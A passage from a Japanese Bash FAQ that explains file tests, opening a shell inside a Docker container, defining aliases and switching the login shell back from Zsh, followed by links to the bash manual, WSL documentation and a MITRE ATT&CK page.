そのパスが存在し、通常のファイルであるかを確認します。`if [ -f /etc/passwd ]` なら真になります。`/etc` はフォルダーなので偽になります。フォルダーには `-d` を使います。

### Dockerのコンテナ内でBashを開くには？

`docker exec -it <CONTAINER> bash` で開けます。もし `bash` が存在しないと表示されたら、イメージが最小構成になっているので、`docker exec -it <CONTAINER> sh` を使ってください。

### Bashでaliasを作るには？

`alias ll='ls -la'` と入力します。ターミナルを閉じるまで有効です。残すには、同じ行を `~/.bashrc` の末尾に追加し、新しいターミナルを開きます。

### Zshを使っている場合、Bashに戻るには？

試すだけなら `bash` と入力します。`exit` で元に戻れます。シェルを恒久的に変更するには `chsh -s /bin/bash` を使い、いったんログアウトして再度ログインしてください。

## 出典

- [bash(1) - Linux manual page](https://man7.org/linux/man-pages/man1/bash.1.html)
- [Install WSL - Microsoft Learn](https://learn.microsoft.com/en-us/windows/wsl/install)
- [Command and Scripting Interpreter: Unix Shell, T1059.004 - MITRE ATT&CK](https://attack.mitre.org/techniques/T1059/004/)
